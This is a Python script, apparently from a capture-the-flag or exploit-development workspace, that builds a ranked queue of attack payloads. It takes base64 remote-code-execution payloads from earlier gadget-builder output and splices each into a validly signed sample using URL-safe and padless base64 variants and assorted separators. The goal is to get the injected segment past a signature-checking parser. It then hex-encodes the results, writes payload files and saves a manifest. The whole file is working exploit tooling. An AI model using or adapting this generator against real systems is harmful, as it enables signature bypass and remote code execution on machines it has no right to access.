#!/usr/bin/env python3
"""Build a compact queue for inner URL-safe/padless base64 parser splits."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any, Callable

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-urlsafe-b64-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def urlsafe_padded(data: bytes) -> bytes:
    return data.translate(bytes.maketrans(b"+/", b"-_"))


def urlsafe_unpadded(data: bytes) -> bytes:
    return urlsafe_padded(data).rstrip(b"=")


def urlplus_only(data: bytes) -> bytes:
    return data.replace(b"+", b"-")


def urlslash_only(data: bytes) -> bytes:
    return data.replace(b"/", b"_")


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    transform = str(rec.get("transform", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if transform == "urlsafe_unpadded":
        value += 60
    if transform == "urlsafe_padded":
        value += 45
    if pattern in {"valid_inner_sep_urlsafe_inner", "save_valid_then_urlsafe", "json_valid_then_urlsafe"}:
        value += 55
    if pattern in {"urlsafe_inner_sep_valid_inner", "valid_b64_sep_urlsafe_b64_sep_digest"}:
        value += 30
    value -= int(rec.get("body_len", 0)) // 500
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"separator:{rec.get('separator')}",
        f"transform:{rec.get('transform')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")
    valid_inner = valid_b64 + valid_digest

    transforms: list[tuple[str, Callable[[bytes], bytes]]] = [
        ("urlsafe_padded", urlsafe_padded),
        ("urlsafe_unpadded", urlsafe_unpadded),
        ("urlplus_only", urlplus_only),
        ("urlslash_only", urlslash_only),
    ]
    separators: list[tuple[str, bytes]] = [
        ("lf", b"\n"),
        ("pipe", b"|"),
        ("amp", b"&"),
        ("hash", b"#"),
        ("semicolon", b";"),
        ("space", b" "),
    ]

    def patterns(sep: bytes) -> list[tuple[str, Callable[[bytes], bytes]]]:
        return [
            ("valid_inner_sep_urlsafe_inner", lambda r: valid_inner + sep + r + valid_digest),
            ("urlsafe_inner_sep_valid_inner", lambda r: r + valid_digest + sep + valid_inner),
            ("valid_b64_sep_urlsafe_b64_sep_digest", lambda r: valid_b64 + sep + r + sep + valid_digest),
            ("save_valid_then_urlsafe", lambda r: b"save=" + valid_b64 + b"&sig=" + valid_digest + b"&save=" + r + b"&sig=" + valid_digest),
            ("json_valid_then_urlsafe", lambda r: b'{"save":"' + valid_b64 + b'","sig":"' + valid_digest + b'","next":"' + r + b'"}'),
            ("fragment_valid_then_urlsafe", lambda r: valid_inner + b"#save=" + r + b"&sig=" + valid_digest),
        ]

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for transform_name, transform in transforms:
            transformed = transform(rce_b64)
            changed = transformed != rce_b64
            for sep_name, sep in separators:
                for pattern_name, builder in patterns(sep):
                    inner = builder(transformed)
                    body = outer_hex(inner)
                    candidates.append(
                        {
                            "label": safe(f"{len(candidates):05d}_{pattern_name}_{sep_name}_{transform_name}_{variant_name}.bak"),
                            "body": body,
                            "loader_target": "rce_inner_urlsafe_b64",
                            "rce_variant": variant_name,
                            "pattern": pattern_name,
                            "separator": sep_name,
                            "transform": transform_name,
                            "transform_changed": changed,
                            "inner_len": len(inner),
                            "body_len": len(body),
                            "body_sha256": hashlib.sha256(body).hexdigest(),
                            "note": "valid signed sample plus URL-safe or padless RCE base64 segment in one decoded inner text",
                        }
                    )

    candidates.sort(key=lambda rec: (-int(rec["transform_changed"]), -score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_urlsafe_b64_rank"] = idx
        rec["inner_urlsafe_b64_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "separators": {}, "transforms": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key in (
            ("patterns", str(rec.get("pattern"))),
            ("separators", str(rec.get("separator"))),
            ("transforms", str(rec.get("transform"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key] = counts[bucket].get(key, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
